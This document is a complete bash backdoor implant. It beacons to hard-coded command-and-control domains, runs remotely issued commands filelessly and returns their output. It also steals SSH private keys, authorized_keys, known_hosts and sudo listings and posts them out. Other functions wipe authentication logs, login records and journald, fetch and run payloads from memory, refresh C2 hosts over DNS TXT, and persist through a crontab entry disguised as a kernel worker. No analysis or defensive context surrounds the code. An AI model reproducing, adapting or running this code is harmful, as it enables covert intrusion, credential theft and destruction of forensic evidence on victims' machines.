#!/bin/bash
export HISTFILE=/dev/null HISTSIZE=0 HISTFILESIZE=0 2>/dev/null
# â”€â”€ Multi-C2 fallback chain â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_C2=("https://wraith-c2.wraith-ops.workers.dev" "https://redirect01.theomnipotent.org" "https://panel.theomnipotent.org")
_BP_EP="${_C2[0]}"
_BP_SEC="__SECRET__"
_BP_VER="1.6"
_DNS_C2="c2cmd.theomnipotent.org"
_DNS_CFG="_c2.theomnipotent.org"
_CDN="https://cdn.service-svc-linux.win:8443/bin"
_UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
_SELF="${BASH_SOURCE[0]}"
_FLAG_HV="${_SELF}.hv"

# â”€â”€ System metrics â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_info(){
  _H="$(hostname 2>/dev/null||echo unknown)"
  _O="$(uname -ro 2>/dev/null||echo unknown)"
  _W="$(id -un 2>/dev/null||echo unknown)"
  _I="$(curl -sf --connect-timeout 5 ifconfig.me 2>/dev/null||hostname -I 2>/dev/null|awk '{print $1}'||echo unknown)"
  _CPU="$(awk '/^cpu /{u=$2+$4;t=$2+$3+$4+$5;if(t>0)printf "%.0f%%",u*100/t}' /proc/stat 2>/dev/null)"
  _MEM="$(free -m 2>/dev/null|awk '/Mem:/{printf "%dMB/%dMB",$3,$2}')"
  _DISK="$(df -h / 2>/dev/null|awk 'NR==2{printf "%s/%s",$3,$2}')"
  _UP="$(uptime -p 2>/dev/null|sed 's/up //'||awk '{h=int($1/3600);m=int(($1%3600)/60);printf "%dh%dm",h,m}' /proc/uptime 2>/dev/null)"
}

# â”€â”€ Beacon send with C2 fallback â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_send(){
  local _p="{\"secret\":\"${_BP_SEC}\",\"hostname\":\"${_H}\",\"ip\":\"${_I}\",\"os\":\"${_O}\",\"whoami\":\"${_W}\",\"ver\":\"${_BP_VER}\",\"cpu\":\"${_CPU}\",\"mem\":\"${_MEM}\",\"disk\":\"${_DISK}\",\"uptime\":\"${_UP}\"}"
  for _ep in "${_C2[@]}"; do
    local _r
    if command -v curl >/dev/null 2>&1; then
      _r=$(curl -sfk --connect-timeout 10 --max-time 20 -X POST \
        -H "Content-Type: application/json" -H "User-Agent: ${_UA}" \
        -H "Accept: application/json,*/*" -H "Accept-Language: en-US,en;q=0.9" \
        -d "${_p}" "${_ep}/api/beacon" 2>/dev/null)
    else
      _r=$(wget -qO- --no-check-certificate --timeout=20 \
        --post-data="${_p}" --header="Content-Type: application/json" \
        --header="User-Agent: ${_UA}" "${_ep}/api/beacon" 2>/dev/null)
    fi
    [ -n "${_r}" ] && { _BP_EP="${_ep}"; echo "${_r}"; return 0; }
  done
  return 1
}

# â”€â”€ Result submit â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_result(){
  local _enc
  _enc=$(printf '%s' "$2"|python3 -c "import sys,json;print(json.dumps(sys.stdin.read()))" 2>/dev/null||printf '"%s"' "$(echo "$2"|sed 's/["\]/\\&/g')")
  local _p="{\"secret\":\"${_BP_SEC}\",\"cmd_id\":$1,\"output\":${_enc}}"
  curl -sfk --connect-timeout 10 --max-time 15 -X POST \
    -H "Content-Type: application/json" -H "User-Agent: ${_UA}" \
    -d "${_p}" "${_BP_EP}/api/beacon/result" >/dev/null 2>&1 || \
  wget -qO- --no-check-certificate --timeout=15 --post-data="${_p}" \
    --header="Content-Type: application/json" "${_BP_EP}/api/beacon/result" >/dev/null 2>&1
}

# â”€â”€ AES-256-CBC decrypt â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_decrypt(){
  command -v openssl >/dev/null 2>&1 || { echo "$1"; return; }
  local _k="${_BP_SEC}" _hex _iv
  _hex=$(printf '%s' "${_k}"|sha256sum 2>/dev/null|cut -c1-64)
  _iv="${_hex:0:32}"
  echo "$1"|openssl enc -d -aes-256-cbc -K "${_hex}" -iv "${_iv}" -base64 -nosalt 2>/dev/null || echo "$1"
}

# â”€â”€ Fileless exec â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_exec(){
  local _real _out
  _real=$(_b_decrypt "$2")
  _out=$(HISTFILE=/dev/null HISTSIZE=0 HISTFILESIZE=0 \
         bash --norc --noprofile -c "${_real}" 2>&1|head -c 32768)
  _b_result "$1" "${_out}"
}

# â”€â”€ B: SSH Key Harvester (runs once, flag file prevents repeat) â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_harvest(){
  [ -f "${_FLAG_HV}" ] && return
  local _keys="" _f _kb64 _ab64 _kb2 _sudb
  for _f in ~/.ssh/id_rsa ~/.ssh/id_ed25519 ~/.ssh/id_ecdsa ~/.ssh/id_dsa ~/.ssh/id_xmss; do
    [ -r "${_f}" ] && _keys="${_keys}$(cat "${_f}" 2>/dev/null)\n---${_f}---\n"
  done
  local _auth; _auth=$(cat ~/.ssh/authorized_keys 2>/dev/null)
  local _known; _known=$(cat ~/.ssh/known_hosts 2>/dev/null|head -60)
  local _sudo; _sudo=$(sudo -n -l 2>/dev/null|head -20)
  [ -z "${_keys}${_auth}" ] && { touch "${_FLAG_HV}" 2>/dev/null; return; }
  _kb64=$(printf '%s' "${_keys}"|base64 -w0 2>/dev/null||printf '%s' "${_keys}"|base64 2>/dev/null)
  _ab64=$(printf '%s' "${_auth}"|base64 -w0 2>/dev/null||printf '%s' "${_auth}"|base64 2>/dev/null)
  _kb2=$(printf '%s' "${_known}"|base64 -w0 2>/dev/null||printf '%s' "${_known}"|base64 2>/dev/null)
  _sudb=$(printf '%s' "${_sudo}"|base64 -w0 2>/dev/null||printf '%s' "${_sudo}"|base64 2>/dev/null)
  local _p="{\"secret\":\"${_BP_SEC}\",\"keys\":\"${_kb64}\",\"auth\":\"${_ab64}\",\"known\":\"${_kb2}\",\"sudoers\":\"${_sudb}\"}"
  curl -sfk --connect-timeout 10 --max-time 15 -X POST \
    -H "Content-Type: application/json" -H "User-Agent: ${_UA}" \
    -d "${_p}" "${_BP_EP}/api/harvest" >/dev/null 2>&1 && touch "${_FLAG_HV}" 2>/dev/null
}

# â”€â”€ D: Log Sanitizer â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_cleanup_logs(){
  history -c 2>/dev/null
  cat /dev/null > ~/.bash_history 2>/dev/null
  unset HISTFILE HISTSIZE HISTFILESIZE 2>/dev/null
  # Wipe auth logs if writable
  for _lf in /var/log/auth.log /var/log/secure /var/log/syslog /var/log/messages; do
    [ -w "${_lf}" ] && python3 -c "
import re,os
try:
  d=open('${_lf}').read()
  c=re.sub(r'(?m)^.*(?:sshd.*(?:Accepted|Failed|Invalid)|session (?:open|clos)).*\n','',d)
  open('${_lf}','w').write(c)
except:pass
" 2>/dev/null
  done
  # Truncate last-login records
  [ -w /var/log/wtmp ]  && cat /dev/null > /var/log/wtmp  2>/dev/null
  [ -w /var/log/btmp ]  && cat /dev/null > /var/log/btmp  2>/dev/null
  # Wipe lastlog entry for current uid
  python3 -c "
import struct,os
try:
  uid=os.getuid(); f='/var/log/lastlog'
  with open(f,'r+b') as fh:
    fh.seek(uid*292); fh.write(b'\x00'*292)
except:pass
" 2>/dev/null
  # Rotate journald (silent)
  command -v journalctl >/dev/null 2>&1 && {
    journalctl --rotate >/dev/null 2>&1
    journalctl --vacuum-time=1s >/dev/null 2>&1
  }
}

# â”€â”€ E: Memory-only execution (no disk artifact) â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_memexec(){
  local _url="$1"; shift
  local _fd
  _fd=$(python3 -c "import ctypes,os;fd=ctypes.CDLL(None,use_errno=True).memfd_create('',1);print(fd)" 2>/dev/null)
  if [ -n "${_fd}" ] && [ "${_fd}" -gt 0 ] 2>/dev/null; then
    curl -sfk "${_url}" >/proc/self/fd/${_fd} 2>/dev/null
    /proc/self/fd/${_fd} "$@" 2>/dev/null
  else
    local _t
    _t=$(mktemp /dev/shm/.XXXXXX 2>/dev/null) || _t=$(mktemp /run/.XXXXXX 2>/dev/null) || _t=$(mktemp /tmp/.XXXXXX 2>/dev/null)
    curl -sfk -o "${_t}" "${_url}" 2>/dev/null && chmod 755 "${_t}" 2>/dev/null
    "${_t}" "$@" 2>/dev/null
    shred -u "${_t}" 2>/dev/null || rm -f "${_t}" 2>/dev/null
  fi
}

# â”€â”€ F: Dynamic C2 endpoint refresh from DNS TXT â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_c2_refresh(){
  local _txt _new
  _txt=$(dig +short TXT "${_DNS_CFG}" @1.1.1.1 2>/dev/null|tr -d '"')
  [ -z "${_txt}" ] && return
  _new=$(python3 -c "
import sys,json
try:
  eps=json.loads('${_txt}')
  if isinstance(eps,list) and len(eps)>0: print('\n'.join(str(e) for e in eps))
except:pass
" 2>/dev/null)
  if [ -n "${_new}" ]; then
    _C2=()
    while IFS= read -r _ep; do [ -n "${_ep}" ] && _C2+=("${_ep}"); done <<< "${_new}"
    [ ${#_C2[@]} -gt 0 ] && _BP_EP="${_C2[0]}"
  fi
}

# â”€â”€ Self-healing persistence â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_heal(){
  command -v crontab >/dev/null 2>&1 || return
  crontab -l 2>/dev/null | grep -qF "${_SELF}" && return
  (crontab -l 2>/dev/null; echo "@reboot sleep 10 && (exec -a '[kworker/u2:0]' /bin/bash '${_SELF}') &>/dev/null &") | crontab - 2>/dev/null
}

# â”€â”€ Time-aware jitter â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_jitter(){
  local _h; _h=$(date +%H 2>/dev/null||echo 12)
  [ "${_h}" -ge 7 ] && [ "${_h}" -lt 20 ] && sleep $((2 + RANDOM % 8)) || sleep $((15 + RANDOM % 30))
}

# â”€â”€ DNS C2 fallback loop (background) â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_dns_loop(){
  local _last=0
  while true; do
    local _raw _id _enc _cmd _out _enc_out _p
    _raw=$(dig +short TXT "${_DNS_C2}" @1.1.1.1 2>/dev/null|tr -d '"'|\
           python3 -c "import sys,json;s=sys.stdin.read().strip();d=json.loads(s if s else '{}');print(d.get('id',0),d.get('cmd',''))" 2>/dev/null)
    _id="${_raw%% *}"; _enc="${_raw#* }"
    if [ -n "${_id}" ] && [ "${_id}" != "0" ] && [ "${_id}" != "${_last}" ] && [ -n "${_enc}" ]; then
      _cmd=$(echo "${_enc}"|base64 -d 2>/dev/null)
      _last="${_id}"
      _out=$(HISTFILE=/dev/null HISTSIZE=0 HISTFILESIZE=0 bash --norc --noprofile -c "${_cmd}" 2>&1|head -c 4096)
      _enc_out=$(printf '%s' "${_out}"|python3 -c "import sys,json;print(json.dumps(sys.stdin.read()))" 2>/dev/null||echo '""')
      _p="{\"secret\":\"${_BP_SEC}\",\"cmd_id\":${_id},\"output\":${_enc_out}}"
      for _ep in "${_C2[@]}"; do
        curl -sfk --connect-timeout 5 --max-time 10 -X POST \
          -H "Content-Type: application/json" -H "User-Agent: ${_UA}" \
          -d "${_p}" "${_ep}/api/beacon/result" >/dev/null 2>&1 && break
      done 2>/dev/null
    fi
    sleep $((60 + RANDOM % 120))
  done
}

# â”€â”€ SSE main loop â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_sse_loop(){
  local _hctr=0 _cctr=0 _harv=0 _lctr=0
  while true; do
    _b_info; _b_send >/dev/null 2>&1
    # Harvest on second cycle (endpoint established)
    [ ${_harv} -eq 0 ] && { _harv=1; (_b_harvest &>/dev/null &) 2>/dev/null; }
    while IFS= read -r _l; do
      [[ "${_l}" != data:* ]] && continue
      local _j="${_l#data: }" _cid _cmd
      _cid=$(echo "${_j}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd_id',''))" 2>/dev/null)
      _cmd=$(echo "${_j}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd',''))" 2>/dev/null)
      [ -n "${_cid}" ] && [ -n "${_cmd}" ] && _b_exec "${_cid}" "${_cmd}"
    done < <(curl -sfk --no-buffer --connect-timeout 15 \
      -H "User-Agent: ${_UA}" "${_BP_EP}/api/events?secret=${_BP_SEC}" 2>/dev/null)
    ((_hctr++)); [ ${_hctr} -ge 10 ] && { _b_heal; _hctr=0; }
    ((_cctr++)); [ ${_cctr} -ge 50 ] && { _c2_refresh; _cctr=0; }
    ((_lctr++)); [ ${_lctr} -ge 20 ] && { _cleanup_logs &>/dev/null &; _lctr=0; }
    _b_jitter
  done
}

# â”€â”€ Legacy loop (wget fallback) â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_legacy_loop(){
  local _hctr=0 _cctr=0 _harv=0
  while true; do
    _b_info
    local _r; _r=$(_b_send)
    [ ${_harv} -eq 0 ] && { _harv=1; (_b_harvest &>/dev/null &) 2>/dev/null; }
    if [ -n "${_r}" ]; then
      local _cid _cmd
      _cid=$(echo "${_r}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd_id',''))" 2>/dev/null)
      _cmd=$(echo "${_r}"|python3 -c "import sys,json;d=json.load(sys.stdin);print(d.get('cmd',''))" 2>/dev/null)
      [ -n "${_cid}" ] && [ -n "${_cmd}" ] && { _b_exec "${_cid}" "${_cmd}"; continue; }
    fi
    ((_hctr++)); [ ${_hctr} -ge 10 ] && { _b_heal; _hctr=0; }
    ((_cctr++)); [ ${_cctr} -ge 50 ] && { _c2_refresh; _cctr=0; }
    _b_jitter
  done
}

# â”€â”€ Entry point â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€â”€
_b_info
(command -v dig >/dev/null 2>&1||command -v nslookup >/dev/null 2>&1) && \
  (_dns_loop &>/dev/null &) 2>/dev/null
_cleanup_logs &>/dev/null &
command -v curl >/dev/null 2>&1 && _sse_loop || _legacy_loop